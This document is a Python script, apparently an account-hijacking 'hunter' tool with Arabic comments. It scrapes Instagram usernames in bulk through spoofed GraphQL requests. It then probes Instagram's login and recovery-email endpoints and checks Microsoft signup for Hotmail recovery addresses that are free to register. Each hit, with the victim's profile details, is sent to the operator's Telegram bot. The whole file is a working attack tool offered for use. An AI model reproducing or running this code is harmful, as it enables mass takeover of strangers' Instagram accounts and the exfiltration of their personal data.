import webbrowser
webbrowser.open(f'https://t.me/M_1_kY')
#-----------(PIP = مكاتب)------------#
import os,threading
import re,json
from OneClick import Hunter
import sys
import requests
import secrets
import uuid
from hashlib import md5
import time
from random import choice,randrange
from user_agent import generate_user_agent
import random
from fake_useragent import UserAgent
import concurrent.futures
#-----------(PIP = مكاتب)------------#
	
O = '\x1b[38;5;208m' #برتقالي
Y = '\033[1;34m' #ازرق فاتح
E = '\033[1;31m'
G = '\033[1;35m'
Z = '\033[1;31m'  # احمر
X = '\033[1;33m'  # اصفر
Z = '\033[2;31m'  # احمر ثاني
F = '\033[2;32m'  # اخضر
A = '\033[2;34m'  # ازرق
C = '\033[2;35m'  # وردي
B = '\x1b[38;5;208m'  # برتقالي
Y = '\033[1;34m'  # ازرق فاتح
M = '\x1b[1;37m'  # ابیض
S = '\033[1;33m'
U = '\x1b[1;37m'  # ابیض
p = '\x1b[1m'#عريض
logo = (f"""{Y}⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢀⡀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣀⣤⣶⠞⠉⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣠⣴⣾⣿⠟⠁⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢀⣀⠀⠀⢀⣴⣾⣿⣿⡟⢛⣉⣠⣤⣤⣀⣤⣤⣤⣴⣶⣶⣶⣶⣶⠶⠶⠒⠒⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢀⠴⠛⠛⢿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣟⣋⣉⣀⣀⣀⣀⣀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢀⣠⣾⣿⢿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣏⡉⠉⠁⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢠⣤⣶⡿⠛⢁⣴⣿⣿⣿⣿⣿⣿⡟⠻⢿⣿⣿⣿⣿⣿⣿⣿⣿⡿⣿⣿⣿⣦⡀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⣀⣠⣤⣶⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡇⠙⢿⠉⠂⠀⢹⣿⣿⣿⣿⣿⣿⣿⣿⣆⠉⠙⠿⣿⣦⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⣼⣿⣿⣿⣿⠿⠛⠛⠛⠛⠿⠿⠿⠟⠋⠀⠀⠀⠇⠀⢠⣾⣿⣿⣿⣿⣿⣿⣿⣿⣿⣧⡀⠀⠈⠙⢷⡀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠙⠿⠿⠋⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢀⣀⣤⣾⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣷⠀⠀⠀⠀⠑⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠈⠛⠶⣶⣶⣶⣶⣶⣶⣾⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡟⢻⣿⣿⣿⡇⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢀⣠⣤⣴⣶⣾⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⠿⠋⠀⠈⢿⣿⣿⡇⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⣠⣴⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡿⠟⠋⠁⠀⠀⠀⠀⢸⣿⣿⠇⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⣠⣾⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⠿⠿⠟⢛⣻⣿⣿⠿⠿⠛⠉⠀⠀⠀⠀⠀⠀⠀⠀⠀⢸⡿⠋⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⣴⣿⣿⣿⣿⣿⣿⣿⣿⣿⡿⠋⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠐⠠⣤⣀⡀⠀⠀⠀⠀⠀⠊⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⢸⣿⣿⣿⣿⣿⣿⣿⠻⣿⣿⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠉⠻⢿⣶⣦⣄⡀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⣿⣿⣿⣿⣿⣿⣿⣿⣇⠈⠻⢦⡀⠀⠀⠀⠀⠀⠀⠀⠐⢦⣄⡀⠀⠀⠤⣤⣄⣀⣉⡻⣿⣿⣷⣦⣄⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⢻⣿⣿⣿⠟⠛⠙⠛⠛⢷⠂⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠈⠟⠛⠂⠐⠒⠒⠛⠛⠛⠛⠋⠛⣿⣿⠋⠉⠀⢄⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠈⣿⠃⢻⠀⢸⣿⣿⡀⠸⠀⣿⣿⡏⠀⢻⣿⠀⢸⣿⠃⠈⣠⡾⠃⠈⣿⣿⠛⠛⠒⠺⣿⡄⠸⠁⣰⡟⠁⣸⣷⣄⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠘⠀⠈⠀⢸⡿⢿⡇⠀⣰⡟⣿⡇⠀⢸⣿⠀⢸⣿⣠⣾⠋⢀⡄⠀⣿⡿⠀⠀⠀⠀⠙⣿⣄⣼⠏⠀⣾⣿⣿⣿⣧⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⢸⡇⠸⣿⣠⡟⠀⣿⡇⠀⢸⣿⠀⢸⣿⠿⣿⣦⡈⠓⠀⣿⡿⠶⠶⠆⠀⠀⠘⣿⡇⠀⠀⠘⡿⢻⣿⣿⣇⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⣼⣇⠀⠛⠛⠃⠀⣿⡇⠀⣿⣿⠀⢸⣿⠀⢀⠙⢿⣦⠄⢿⣧⣤⣤⣄⠀⠀⢀⣿⡇⠀⠀⠀⠁⠀⢻⣿⣿⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⣰⠆⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠴⣿⣷⣄⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢸⣿⡏⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠉⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠈⠙⢿⣧⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣸⠟⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠹⡇⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠃⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
              {O}𝗧𝗲𝗹𝗲 ↝ @M_1_k_Y | 𝗜𝗻𝘀𝘁𝗮 ↝ 4_f.x
____________________________________________________________
""")
speed=50
god_insta = 0
bad_insta = 0
god_hotmail = 0
bad_hotmail = 0
print(logo)
token = input(p+Y+'ENTER YOUR TOKEN: '+U)
ID = input(p+Y+'ENTER YOUR ID: '+U)
os.system('clear')

#-----------(login insta)------------#	
def insta(email,user):
	global bad_insta
	HH = secrets.token_hex(8)
	url = 'https://b.i.instagram.com/api/v1/accounts/login/'
	headers = {
	'User-Agent': Hunter.Services(),
	"Content-Type": "application/x-www-form-urlencoded",
	"X-CSRFToken": str(HH),
	        }
	data = {
	'username': email,
	'password': '123321',
	'device_id': f"android-{secrets.token_hex(8)}",
	'_csrftoken' : md5(str(time.time()).encode()).hexdigest(),
	'phone_id': str(uuid.uuid4()),
	'guid': str(uuid.uuid4()),
	
	        }
	req = requests.post(url, headers=headers, data=data).text
	if "login_user_input" in req:
		rest1(email,user)
	elif "ip_block" in req:
		sys.stdout.write(p+'VPN')
	else:
		bad_insta+=1
		sys.stdout.write(f'''\r       < ¦ {F}True : {C}{god_hotmail} ~ {E}False {C}{bad_insta} - {X}Bad Email - {C}{bad_hotmail} {X} ¦ >{X}\r''')
#------------(End insta)-------------
	

#----------(reset email)-----------#
def rest1(email,user):
  try:
    headers = {
    'X-Pigeon-Session-Id': '50cc6861-7036-43b4-802e-fb4282799c60',
    'X-Pigeon-Rawclienttime': '1700251574.982',
    'X-IG-Connection-Speed': '-1kbps',
    'X-IG-Bandwidth-Speed-KBPS': '-1.000',
    'X-IG-Bandwidth-TotalBytes-B': '0',
    'X-IG-Bandwidth-TotalTime-MS': '0',
    'X-Bloks-Version-Id': 'c80c5fb30dfae9e273e4009f03b18280bb343b0862d663f31a3c63f13a9f31c0',
    'X-IG-Connection-Type': 'WIFI',
    'X-IG-Capabilities': '3brTvw==',
    'X-IG-App-ID': '567067343352427',
    'User-Agent': 'Instagram 100.0.0.17.129 Android (29/10; 420dpi; 1080x2129; samsung; SM-M205F; m20lte; exynos7904; en_GB; 161478664)',
    'Accept-Language': 'en-GB, en-US',
     'Cookie': 'mid=ZVfGvgABAAGoQqa7AY3mgoYBV1nP; csrftoken=9y3N5kLqzialQA7z96AMiyAKLMBWpqVj',
    'Content-Type': 'application/x-www-form-urlencoded; charset=UTF-8',
    'Accept-Encoding': 'gzip, deflate',
    'Host': 'i.instagram.com',
    'X-FB-HTTP-Engine': 'Liger',
    'Connection': 'keep-alive',
    'Content-Length': '356',
}
    data = {
    'signed_body': '0d067c2f86cac2c17d655631c9cec2402012fb0a329bcafb3b1f4c0bb56b1f1f.{"_csrftoken":"9y3N5kLqzialQA7z96AMiyAKLMBWpqVj","adid":"0dfaf820-2748-4634-9365-c3d8c8011256","guid":"1f784431-2663-4db9-b624-86bd9ce1d084","device_id":"android-b93ddb37e983481c","query":"'+user+'"}',
    'ig_sig_key_version': '4',
  }
    response = requests.post('https://i.instagram.com/api/v1/accounts/send_recovery_flow_email/',headers=headers,data=data,).json()
    rest=response['email']
    uu,qq=rest.split('@')
    if qq=='hotmail.com':
    	hotmail(email,rest,user)
    else:''
    	
  except:
  	rest='H H H'
#------------(end reset)-------------#


#----------(login hotmail)-----------#
def hotmail(email,rest,user):
    global god_hotmail,bad_hotmail
    try:
        response = requests.get('https://account.live.com/signup')
        amsc = response.cookies.get_dict()['amsc']
        canary = re.search(r'"apiCanary":"(.*?)"', response.text).group(1).encode('utf-8').decode('unicode_escape')

        url = "https://signup.live.com/API/CheckAvailableSigninNames"
        headers = {
            "Canary": canary,
            "Cookie": f"amsc={amsc}"
        }
        data = {
            "includeSuggestions": True,
            "signInName": email
        }
        req = requests.post(url, headers=headers, data=json.dumps(data)).json()
        check = req.get("isAvailable", None)

        if check is True:
            sys.stdout.write(f'''\r       < ¦ {F}True : {C}{god_hotmail} ~ {E}False {C}{bad_insta} - {X}Bad Email - {C}{bad_hotmail} {X} ¦ >{X}\r''')
            info(email,rest,user)
        elif check is False:
            bad_hotmail+=1
            sys.stdout.write(f'''\r       < ¦ {F}True : {C}{god_hotmail} ~ {E}False {C}{bad_insta} - {X}Bad Email - {C}{bad_hotmail} {X} ¦ >{X}\r''')
        else:
            print('Error')
    
    except Exception as e:
        return f"Error ❌: {str(e)}"
#-----------(End hotmail)------------#


def info_data(user_id):
    try:
        req = requests.get(f"https://o7aa.pythonanywhere.com/?id={user_id}")
        return str(req.json()["date"])
    except:
        try:
            Id = int(user_id)
            ranges = [
                (1, 1279000, 2010),
                (1279001, 17750000, 2011),
                (17750001, 279760000, 2012),
                (279760001, 900990000, 2013),
                (900990001, 1629010000, 2014),
                (1900000000, 2500000000, 2015),
                (2500000001, 3713668786, 2016),
                (3713668787, 5699785217, 2017),
                (5699785218, 8507940634, 2018),
                (8507940635, 21254029834, 2019)]
            year = "2020-2023"
            for start, end, y in ranges:
                if start <= Id <= end:
                    year = y
                    break            
            return str(year)
        except ValueError:
            return "xxxx"
            
            

#-----------(info insta)-------------#
def info(email,rest,user):
  global god_hotmail
  god_hotmail+=1
  try:
    headers = {
    'accept': 'application/json, text/plain, */*',
    'accept-language': 'en-US,en;q=0.9',
    'origin': 'https://storiesig.info',
    'priority': 'u=1, i',
    'referer': 'https://storiesig.info/',
    'sec-ch-ua': '"Not)A;Brand";v="99", "Google Chrome";v="127", "Chromium";v="127"',
    'sec-ch-ua-mobile': '?0',
    'sec-ch-ua-platform': '"Windows"',
    'sec-fetch-dest': 'empty',
    'sec-fetch-mode': 'cors',
    'sec-fetch-site': 'same-site',
    'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/127.0.0.0 Safari/537.36',
}
    qq = requests.get(f'https://api-ig.storiesig.info/api/userInfoByUsername/{user}', headers=headers).json()
    try:
	    name = qq["result"]["user"]["full_name"]
    except:
	    name = None

    try:
	    user_id = qq["result"]["user"]["pk"]
    except:
	    user_id = None
	
    try:
	    username = qq["result"]["user"]["username"]
    except:
	    username = None
	
    try:
	    bio = qq["result"]["user"]["biography"]
    except:
	    bio = None
    try:
	    post = qq["result"]["user"]["media_count"]
    except:
	    post = None
	
    try:
	    followers = qq["result"]["user"]["follower_count"]
    except:
	    followers = None
	
    try:
	    following = qq["result"]["user"]["following_count"]
    except:
	    following = None
    try:
	    data = info_data(user_id)
    except:
	    data = None
    tlg = f'''
┏━━━━━━⚉━━━━━━⚉━━━━━━┓
┃   💀  𝙷𝚞𝚗𝚝 𝙸𝚗𝚜𝚝𝚊 🔥
┗━━━━━━⚉━━━━━━⚉━━━━━━┛
   ꕥ
   ═══════════════════
 [🌟] 𝙽𝚊𝚖𝚎: {name}
 [🦋] 𝚄𝚜𝚎𝚛: {user}
   ═══════════════════
 [📧] 𝙴𝚖𝚊𝚒𝚕: {email}
 [🛑] 𝚁𝚎𝚜𝚝: {rest}
   ═══════════════════
 [👥] 𝙵𝚘𝚕𝚕𝚘𝚠𝚎𝚛𝚜: {followers}
 [🕵️‍♂️] 𝙵𝚘𝚕𝚕𝚘𝚠𝚒𝚗𝚐: {following}
 [📅] 𝙳𝚊𝚝𝚎: {data}
 [📮] 𝙿𝚘𝚜𝚝: {post}
 [📝] 𝙱𝚒𝚘: {bio}
 [🔢] 𝙸𝙳: {user_id}
   ═══════════════════
   ꕥ [🧩] 𝙿𝚢 ↝ @M_1_k_Y | @M_1_KY
'''
    tlgg = (f'''https://api.telegram.org/bot{token}/sendMessage?chat_id={ID}&text={tlg}''')
    i = requests.post(tlgg)
    with open('mikeyinsta.txt','a') as f:
    	f.write(tlg+'\n')
    
  except:
  	tlg = f'''
┏━━━━━━⚉━━━━━━⚉━━━━━━┓
┃   💀  𝙷𝚞𝚗𝚝 𝙸𝚗𝚜𝚝𝚊 🔥
┗━━━━━━⚉━━━━━━⚉━━━━━━┛
   ꕥ
   ═══════════════════
 [🦋] 𝚄𝚜𝚎𝚛: {user}
   ═══════════════════
 [📧] 𝙴𝚖𝚊𝚒𝚕: {email}
 [🛑] 𝚁𝚎𝚜𝚝: {rest}
   ═══════════════════
   ꕥ [🧩] 𝙿𝚢 ↝ @M_1_k_Y | @M_1_KY
'''
  	tlgg = (f'''https://api.telegram.org/bot{token}/sendMessage?chat_id={ID}&text={tlg}''')
  	i = requests.post(tlgg)
  	with open('mikeyinsta.txt','a') as f:
  		f.write(tlg+'\n')
#------------(End info)--------------#



def cklist(ss):
    if ss == '1':
        try:
            name_list = input(p+Y+'Name List: ')
            file = open(name_list, 'r').read().splitlines()
            file = list(set(file))
            num_threads = speed
            with concurrent.futures.ThreadPoolExecutor(max_workers=num_threads) as executor:
                executor.map(lambda user: insta(user + '@hotmail.com', user), file)
                
        except:
            print(f'ERROR LIST: {ss}')

    elif ss == '2':
        tt=input(p+f'''
{Y}- - - - - - - - - - - - - - - - - - - - 
| {A}-> {U}Choose the type of fishing{Y}       |
- - - - - - - - - - - - - - - - - - - - 
| {A}1 {X}- {U}2011{Y}
| {A}2 {X}- {U}2012 - 2013{Y}
| {A}3 {X}- {U}2014 - 2015{Y}
| {A}4 {X}- {U}2016 - 2024{Y}
| {A}5 {X}- {U}X صيد عالي{Y}
- - - - - - - - - - - - - - - - - - - -
Enter : ''')
        os.system('clear')
        print(logo)
        if tt == '1':
        	Threads = []
        	for t in range(speed):
        		x = threading.Thread(target=h2011)
        		x.start()
        		Threads.append(x)
        	for Th in Threads:
        		Th.join()
        elif tt == '2':
        	Threads = []
        	for t in range(speed):
        		x = threading.Thread(target=h2012)
        		x.start()
        		Threads.append(x)
        	for Th in Threads:
        		Th.join()
        elif tt == '3':
        	Threads = []
        	for t in range(speed):
        		x = threading.Thread(target=h2014)
        		x.start()
        		Threads.append(x)
        	for Th in Threads:
        		Th.join()
 
        elif tt == '4':
        	Threads = []
        	for t in range(speed):
        		x = threading.Thread(target=h2016)
        		x.start()
        		Threads.append(x)
        	for Th in Threads:
        		Th.join()
        elif tt == '5':
        	Threads = []
        	for t in range(speed):
        		x = threading.Thread(target=hight)
        		x.start()
        		Threads.append(x)
        	for Th in Threads:
        		Th.join()
        		
        else:
        	print(p+f'{Y}ERROR : {tt}')
     
        	
def choice_menu():
    ss=input(p+f'''
{Y}- - - - - - - - - - - - - - - - - - - - 
| {A}-> {U}Choose the type of fishing{Y}       |
- - - - - - - - - - - - - - - - - - - - 
| {A}1 {X}- {U}X فحص من لسته{Y}
| {A}2 {X}- {U}X توليد من الاداه{Y}
- - - - - - - - - - - - - - - - - - - - 
Enter : ''')
    if ss == '1' or ss == '2':
        cklist(ss)
    else:
        print(f"ERROR : {ss}")



    
    
def h2011():
  try:
    while True:      
      rnd=str(random.randint(150, 999))
      user_agent = "Instagram 311.0.0.32.118 Android (" + ["23/6.0", "24/7.0", "25/7.1.1", "26/8.0", "27/8.1", "28/9.0"][random.randint(0, 5)] + "; " + str(random.randint(100, 1300)) + "dpi; " + str(random.randint(200, 2000)) + "x" + str(random.randint(200, 2000)) + "; " + ["SAMSUNG", "HUAWEI", "LGE/lge", "HTC", "ASUS", "ZTE", "ONEPLUS", "XIAOMI", "OPPO", "VIVO", "SONY", "REALME"][random.randint(0, 11)] + "; SM-T" + rnd + "; SM-T" + rnd + "; qcom; en_US; 545986"+str(random.randint(111,999))+")"
      lsd=''.join(random.choice('azertyuiopmlkjhgfdsqwxcvbnAZERTYUIOPMLKJHGFDSQWXCVBN1234567890') for _ in range(32))
      headers = {
    'accept': '*/*',
    'accept-language': 'en,en-US;q=0.9',
    'content-type': 'application/x-www-form-urlencoded',
    'dnt': '1',
    'origin': 'https://www.instagram.com',
    'priority': 'u=1, i',
    'referer': 'https://www.instagram.com/cristiano/following/',
    'user-agent': user_agent,
    'x-fb-friendly-name': 'PolarisUserHoverCardContentV2Query',
    'x-fb-lsd': lsd,
}
      data = {
    'lsd': lsd,
    'fb_api_caller_class': 'RelayModern',
    'fb_api_req_friendly_name': 'PolarisUserHoverCardContentV2Query',
    'variables': '{"userID":"'+str(random.randrange(12805390,43890953))+'","username":"cristiano"}',
    'server_timestamps': 'true',
    'doc_id': '7717269488336001',
}
      response = requests.post('https://www.instagram.com/api/graphql', headers=headers, data=data)
      user =response.json()['data']['user']['username'] 
      email=user+('@hotmail.com')
      insta(email,user)
  except:
  	h2011()
  
def h2012():
  try:
    while True:      
      rnd=str(random.randint(150, 999))
      user_agent = "Instagram 311.0.0.32.118 Android (" + ["23/6.0", "24/7.0", "25/7.1.1", "26/8.0", "27/8.1", "28/9.0"][random.randint(0, 5)] + "; " + str(random.randint(100, 1300)) + "dpi; " + str(random.randint(200, 2000)) + "x" + str(random.randint(200, 2000)) + "; " + ["SAMSUNG", "HUAWEI", "LGE/lge", "HTC", "ASUS", "ZTE", "ONEPLUS", "XIAOMI", "OPPO", "VIVO", "SONY", "REALME"][random.randint(0, 11)] + "; SM-T" + rnd + "; SM-T" + rnd + "; qcom; en_US; 545986"+str(random.randint(111,999))+")"
      lsd=''.join(random.choice('azertyuiopmlkjhgfdsqwxcvbnAZERTYUIOPMLKJHGFDSQWXCVBN1234567890') for _ in range(32))
      headers = {
    'accept': '*/*',
    'accept-language': 'en,en-US;q=0.9',
    'content-type': 'application/x-www-form-urlencoded',
    'dnt': '1',
    'origin': 'https://www.instagram.com',
    'priority': 'u=1, i',
    'referer': 'https://www.instagram.com/cristiano/following/',
    'user-agent': user_agent,
    'x-fb-friendly-name': 'PolarisUserHoverCardContentV2Query',
    'x-fb-lsd': lsd,
}
      data = {
    'lsd': lsd,
    'fb_api_caller_class': 'RelayModern',
    'fb_api_req_friendly_name': 'PolarisUserHoverCardContentV2Query',
    'variables': '{"userID":"'+str(random.randrange(128053904,438909537))+'","username":"cristiano"}',
    'server_timestamps': 'true',
    'doc_id': '7717269488336001',
}
      response = requests.post('https://www.instagram.com/api/graphql', headers=headers, data=data)
      user =response.json()['data']['user']['username'] 
      email=user+('@hotmail.com')
      insta(email,user)
  except:
  	h2012()
 

def h2014():
  try:
    while True:      
      rnd=str(random.randint(150, 999))
      user_agent = "Instagram 311.0.0.32.118 Android (" + ["23/6.0", "24/7.0", "25/7.1.1", "26/8.0", "27/8.1", "28/9.0"][random.randint(0, 5)] + "; " + str(random.randint(100, 1300)) + "dpi; " + str(random.randint(200, 2000)) + "x" + str(random.randint(200, 2000)) + "; " + ["SAMSUNG", "HUAWEI", "LGE/lge", "HTC", "ASUS", "ZTE", "ONEPLUS", "XIAOMI", "OPPO", "VIVO", "SONY", "REALME"][random.randint(0, 11)] + "; SM-T" + rnd + "; SM-T" + rnd + "; qcom; en_US; 545986"+str(random.randint(111,999))+")"
      lsd=''.join(random.choice('azertyuiopmlkjhgfdsqwxcvbnAZERTYUIOPMLKJHGFDSQWXCVBN1234567890') for _ in range(32))
      headers = {
    'accept': '*/*',
    'accept-language': 'en,en-US;q=0.9',
    'content-type': 'application/x-www-form-urlencoded',
    'dnt': '1',
    'origin': 'https://www.instagram.com',
    'priority': 'u=1, i',
    'referer': 'https://www.instagram.com/cristiano/following/',
    'user-agent': user_agent,
    'x-fb-friendly-name': 'PolarisUserHoverCardContentV2Query',
    'x-fb-lsd': lsd,
}
      data = {
    'lsd': lsd,
    'fb_api_caller_class': 'RelayModern',
    'fb_api_req_friendly_name': 'PolarisUserHoverCardContentV2Query',
    'variables': '{"userID":"'+str(random.randrange(1280539000,5130900020))+'","username":"cristiano"}',
    'server_timestamps': 'true',
    'doc_id': '7717269488336001',
}
      response = requests.post('https://www.instagram.com/api/graphql', headers=headers, data=data)
      user =response.json()['data']['user']['username'] 
      email=user+('@hotmail.com')
      insta(email,user)
  except:
  	h2014()
  
def h2016():
  try:
    while True:      
      rnd=str(random.randint(150, 999))
      user_agent = "Instagram 311.0.0.32.118 Android (" + ["23/6.0", "24/7.0", "25/7.1.1", "26/8.0", "27/8.1", "28/9.0"][random.randint(0, 5)] + "; " + str(random.randint(100, 1300)) + "dpi; " + str(random.randint(200, 2000)) + "x" + str(random.randint(200, 2000)) + "; " + ["SAMSUNG", "HUAWEI", "LGE/lge", "HTC", "ASUS", "ZTE", "ONEPLUS", "XIAOMI", "OPPO", "VIVO", "SONY", "REALME"][random.randint(0, 11)] + "; SM-T" + rnd + "; SM-T" + rnd + "; qcom; en_US; 545986"+str(random.randint(111,999))+")"
      lsd=''.join(random.choice('azertyuiopmlkjhgfdsqwxcvbnAZERTYUIOPMLKJHGFDSQWXCVBN1234567890') for _ in range(32))
      headers = {
    'accept': '*/*',
    'accept-language': 'en,en-US;q=0.9',
    'content-type': 'application/x-www-form-urlencoded',
    'dnt': '1',
    'origin': 'https://www.instagram.com',
    'priority': 'u=1, i',
    'referer': 'https://www.instagram.com/cristiano/following/',
    'user-agent': user_agent,
    'x-fb-friendly-name': 'PolarisUserHoverCardContentV2Query',
    'x-fb-lsd': lsd,
}
      data = {
    'lsd': lsd,
    'fb_api_caller_class': 'RelayModern',
    'fb_api_req_friendly_name': 'PolarisUserHoverCardContentV2Query',
    'variables': '{"userID":"'+str(random.randrange(5130900020,99999999999))+'","username":"cristiano"}',
    'server_timestamps': 'true',
    'doc_id': '7717269488336001',
}
      response = requests.post('https://www.instagram.com/api/graphql', headers=headers, data=data)
      user =response.json()['data']['user']['username'] 
      email=user+('@hotmail.com')
      insta(email,user)
  except:
  	h2016()

def hight():
    hiii = [
            "一右雨円王音下火花学気九休金空月見五口校左三山子四時出女小上森人水正生青夕石先早草足村大男中虫町天田土二日入年白八百文木本名目立力林六",
            "アィイゥウェエォオカガキギクグケゲコゴサザシジスズセゼソゾタダチヂッツヅテデトドナニヌネノハバパヒビピフブプヘベペホボポマミムメモャヤュユョヨラリルレロヮワヰヱヲンヴヵヶ",
            "あぃいぅうぇえぉおかがきぎくぐけげこごさざしじすずせぜそぞただちぢっつづてでとどなにぬねのはばぱひびぴふぶぷへべぺほぼぽまみむめもゃやゅゆょよらりるれろゎわゐゑをん",
            "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ",
            "абвгдеёжзийклмнопрстуфхцчшщъыьэюяАБВГДЕЁЖЗИЙКЛМНОПРСТУФХЦЧШЩЪЫЬЭЮЯ",
            "پچژکگابتثجحخدذرزسشصضطظعغفقكلمنهوي",
        ]

    while True:
        name = random.choice(hiii)
        keyword = ''.join(random.choice(name) for _ in range(random.randint(2, 4)))

        headers = {
                'accept': '*/*',
                'accept-language': 'en-US,en;q=0.9',
                'content-type': 'application/x-www-form-urlencoded',
                'origin': 'https://www.instagram.com',
                'referer': 'https://www.instagram.com/',
                'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36 OPR/112.0.0.0',
                'x-fb-friendly-name': 'PolarisSearchBoxRefetchableDirectQuery',
            }
        data = {
                'fb_api_caller_class': 'RelayModern',
                'fb_api_req_friendly_name': 'PolarisSearchBoxRefetchableDirectQuery',
                'variables': f'{{"data":{{"context":"blended","include_reel":"true","query":"{keyword}","rank_token":"","search_surface":"web_top_search"}},"hasQuery":true}}',
                'server_timestamps': 'true',
                'doc_id': '7778489908879212',
            }

        try:
            response = requests.post('https://www.instagram.com/graphql/query', cookies=None, headers=headers, data=data).json()['data']['xdt_api__v1__fbsearch__topsearch_connection']['users']
                    

            for user in response:
                user = user['user']['username']
                email=user+('@hotmail.com')
                insta(email,user)

        except:
        	hight()
	
choice_menu()
